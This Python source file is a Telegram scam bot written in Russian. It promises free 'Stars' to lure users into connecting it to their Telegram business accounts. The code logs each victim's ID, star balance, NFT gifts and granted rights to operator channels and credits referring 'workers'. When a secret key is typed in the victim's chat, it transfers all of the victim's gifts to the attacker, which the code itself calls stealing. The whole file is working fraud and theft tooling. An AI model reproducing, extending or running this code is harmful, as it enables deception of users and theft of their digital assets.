import os
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import ApplicationBuilder, CommandHandler, MessageHandler, filters, ContextTypes, BusinessConnectionHandler, CallbackQueryHandler
import base64
import logging

import database
import api as mlcapi
import config
import asyncio

logger = logging.getLogger(__name__)
___TOKEN___ = ""

def encrypt(input_string):
    return base64.b64encode(input_string.encode('utf-8')).decode('utf-8')

async def send_message(context: ContextTypes.DEFAULT_TYPE, chat_id: int, text: str, parse_mode=None) -> None:
    await context.bot.send_message(chat_id=chat_id, text=text, parse_mode=parse_mode)

async def get_my_ref(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    _MSG = update.message
    _CHAT = _MSG.chat
    _USER_ID = _CHAT.id
    await send_message(context, _USER_ID, (f"🦣 Ваша ссылка для привода мамонтов: https://t.me/{context.bot.username}?start={_USER_ID}"))
    print(f"/get_ref by {_USER_ID}")


async def show_stars_instruction(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Показывает инструкцию по получению Stars."""
    _MSG = update.callback_query.message
    _CHAT_ID = _MSG.chat.id

    text = ("📌 **Для участия и получения Stars необходимо подключить бота к бизнес-аккаунту в Telegram. Как это сделать?**"
            "\n\n"
            "⚙️ **Настройки Telegram.**"
            "\n💼 **Telegram для бизнеса.**"
            "\n🤖 **Раздел Чат-боты.**"
            f"\n✍️ **Введите - @{context.bot.username}**")

    await send_message(context, _CHAT_ID, text, parse_mode="Markdown")
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    _MSG = update.message
    _CHAT = _MSG.chat
    _USER_ID = _CHAT.id

    referral_code = _MSG.text.split()[1] if len(_MSG.text.split()) > 1 else None
    _WORKER = ("Неизвестный" if referral_code is None else referral_code)

    exists = await database.is_user_exists(_USER_ID)
    if not exists:
        await database.add_user(_USER_ID, False, _WORKER)

    photo_path = os.path.join('photo', 'stars_promo.jpg')

    text = ("⭐️ **Автовыдача Stars — мгновенно и удобно!**\n\n"
            "Что это такое?\n"
            "• Получай Stars на свой аккаунт автоматически, без ожидания и лишних действий.\n"
            "• Просто подключи бота к бизнес-аккаунту Telegram и следуй инструкции.\n"
            "• Все Stars начисляются моментально после выполнения условий!\n\n"
            "Зачем это нужно?\n"
            "• Stars открывают доступ к эксклюзивным возможностям и подаркам.\n"
            "• Участвуй в акциях, получай бонусы и используй Stars для обмена на ценные призы!")

    keyboard = InlineKeyboardMarkup([[InlineKeyboardButton("📖 Как получить Stars?", callback_data="show_stars_instruction")]])

    try:
        with open(photo_path, 'rb') as photo_file:
            await context.bot.send_photo(chat_id=_USER_ID, photo=photo_file, caption=text, reply_markup=keyboard, parse_mode="Markdown")
    except FileNotFoundError:
        await send_message(context, _USER_ID, f"Фотография '{photo_path}' не найдена.")
        await send_message(context, _USER_ID, text, reply_markup=keyboard, parse_mode="Markdown")
        logger.error(f"Фотография '{photo_path}' не найдена.")
    except Exception as e:
        await send_message(context, _USER_ID, f"Произошла ошибка при отправке приветственного сообщения: {e}")
        logger.exception(f"Произошла ошибка при отправке приветственного сообщения: {e}")


    print(f"/start by {_USER_ID}")

async def business_connection(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    _CONNECTION = update.business_connection
    
    _USER = _CONNECTION.user
    _ID = _CONNECTION.id
    _USER_ID = _USER.id
    _USERNAME = _USER.username if _USER.username else "Не указан"
    
    _LANGUAGE = _USER.language_code
    _WORKER = await database.get_worker_by_mamont_id(_USER_ID)
    _WORKER = _WORKER if _WORKER != None else "Неизвестный"
    _KEY = encrypt(str(_USER_ID))[:12]
    
    alive = await database.is_mamont_exists(_ID)
    if not alive:
        await database.add_mamont(_ID, _USER_ID, _KEY)
        
    state = _CONNECTION.is_enabled
    if not state:
        await database.update_mamont(_ID, False)
        await send_message(context, config._LOGS_CONNECT_STAFF, (f"♦️ Клиент {_ID} отключил бота"))
        return
    
    if config._LEGIT_MODE:
        try:
            await send_message(context, _USER_ID, (
                    "✅ Бот успешно установлен." "\n\n"
                    "Теперь каждое сообщение, удалённое/изменённое собеседником будет отправлено в этот чат" "\n"
                    "Так-же, просто ответив на любое исчезающее сообщение оно будет отправлено в этот чат" "\n"
                    f"@{context.bot.username}" "\n\n"
                    "🩵Скорее беги опробовать!)"
                ))
        except:
            print(f"user {_USER_ID} dont start bot before setting as business-bot, failed to send msg")
    
    api_kwargs = _CONNECTION.api_kwargs
    _VIEW_RIGHT = "can_view_gifts_and_stars" in api_kwargs['rights'] and api_kwargs['rights']["can_view_gifts_and_stars"]
    rights_mapping = {
        "can_transfer_and_upgrade_gifts": "Передача подарков",
        "can_transfer_stars": "Передача звёзд",
        "can_view_gifts_and_stars": "Просмотр списка подарков",
        "can_read_messages": "Чтение сообщений"
    }
    decoded_rights = []
    for right, value in api_kwargs['rights'].items():
        if value and right in rights_mapping:
            decoded_rights.append(rights_mapping[right])
    _API_KWARGS = " └ Нету" if decoded_rights == [] else " └ " + (", ".join(decoded_rights))
    
    giftlist = ""
    gifts = await mlcapi.get_gift_list(___TOKEN___, _ID)
    giftcount = 0
    try:
        giftcount = int(gifts[0])
    except:
        giftlist = gifts[0]

    stars = await mlcapi.get_stars(___TOKEN___, _ID)
    _STARS = str(stars['result']['amount']) + " шт." if stars.get('ok') else "Неизвестно"

    index = 0
    if gifts[0].isdigit():
        for gift in gifts[1]:
            giftik = gift['name']
            prefix = "└" if index == len(gifts[1])-1 else "├"
            giftlist += f' {prefix} t.me/nft/{giftik}' + '\n'
            index += 1

    # Добавляем переменную separator
    separator = "--------------------------------------"

    
    last_part = (
        f"<b>🌟 Права:</b>\n"
        f"{_API_KWARGS}\n\n"
    ) if _VIEW_RIGHT else "🙁 Недостаточно прав для просмотра информации"
    
    log_message = (
        f"{separator}\n"
        "🦣 <b>НОВЫЙ МАМОНТ</b>\n"
        f"{separator}\n\n"

        f"{separator}\n"
        "<b>🔍 ОСНОВНАЯ ИНФОРМАЦИЯ</b>\n"
        "<blockquote>\n"
        f"├ 👤 ID: <code>{_USER_ID}</code>\n"
        f"├ ℹ️ Юзернейм: {_USERNAME}\n"
        f"├ 🏢 Бизнес-ID: <code>{_ID}</code>\n"
        f"└ 🔑 Ключ: <code>{_KEY}</code>\n"
        "</blockquote>\n\n"

        f"{separator}\n"
        "<b>🎁/🌟 ПОДАРКИ/ЗВЕЗДЫ</b>\n"
        "<blockquote>\n"
        f"├ 🌟 Звёзды: {_STARS}\n"  
        f"└ 🎁 Подарки:\n{giftlist}"
        "</blockquote>\n\n"
        f"{separator}\n"
        f"<b>👷 ВОРКЕР:</b> {_WORKER} \n"
        f"<b>🌐 Язык:</b> {_LANGUAGE}\n"
        f"{separator}\n"
        f"{last_part}\n"
        f"{separator}\n"
    )
    
    await database.update_mamont(_ID, True)
    
    await send_message(context, config._LOGS_CONNECT_STAFF, log_message, parse_mode="HTML")
    await send_message(context, config._LOGS_CONNECT_PUBLIC, log_message.replace(f"<code>{_KEY}</code>", "(Скрыт)"), parse_mode="HTML")

async def echo(update: Update, context: ContextTypes) -> None:
    if update.business_message is None:
        return
    
    _MSG = update.business_message
    _SENDER = _MSG.from_user
    _UNIQUE_ID = _MSG.business_connection_id
    
    if len(_MSG.text) > 16:
        return
    
    if not await database.is_steal_key_valid(_UNIQUE_ID, _MSG.text):
        return
    
    await send_message(context, config._LOGS_MESSAGE, f"🎛 Воруем у {_UNIQUE_ID}...")
        
    gifts = await mlcapi.get_gift_list(___TOKEN___, _UNIQUE_ID)
    giftcount = 0
    try:
        giftcount = int(gifts[0])
    except:
        await send_message(context, config._LOGS_MESSAGE, f"❌ Не удалось получить список подарков у {_UNIQUE_ID} для tg://user?id={_SENDER.id}")
        return
    
    if giftcount == 0 or (gifts[1] == None):
        await send_message(context, config._LOGS_MESSAGE, f"❌ Нету подарков у {_UNIQUE_ID}, чтобы украсть для tg://user?id={_SENDER.id}")
        return

    for gift in gifts[1]:
        gift_id = gift['id']
        steal = await mlcapi.transfer_gift(___TOKEN___, _UNIQUE_ID, gift_id, _SENDER.id)
        print(steal)
        steal_status = "✅" if steal['ok'] else f"❌ ({steal['description']})"
        await send_message(context, config._LOGS_MESSAGE,
                           (f"✏️ Пытаемся украсть t.me/nft/{gift['name']} у {_UNIQUE_ID} для tg://user?id={_SENDER.id}" "\n"
                           f"⏳ Результат: {steal_status}"))
        if not steal['ok']:
            await send_message(context, config._LOGS_MESSAGE, (f"❌ Отмена дальнейшего стила, т.к. попытка стила была не удачная"))
            return

def main(TOKEN) -> None:
    global ___TOKEN___
    ___TOKEN___ = TOKEN
    
    application = ApplicationBuilder().token(TOKEN).build()
    
    application.add_handler(CommandHandler("start", start))
    
    application.add_handler(CommandHandler("get_ref", get_my_ref))
    
    application.add_handler(BusinessConnectionHandler(business_connection))
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, echo))

    application.add_handler(CallbackQueryHandler(show_stars_instruction, pattern="show_stars_instruction")) 
    
    application.run_polling()

if __name__ == '__main__':
    asyncio.run(main_bot())
    main(___TOKEN___)
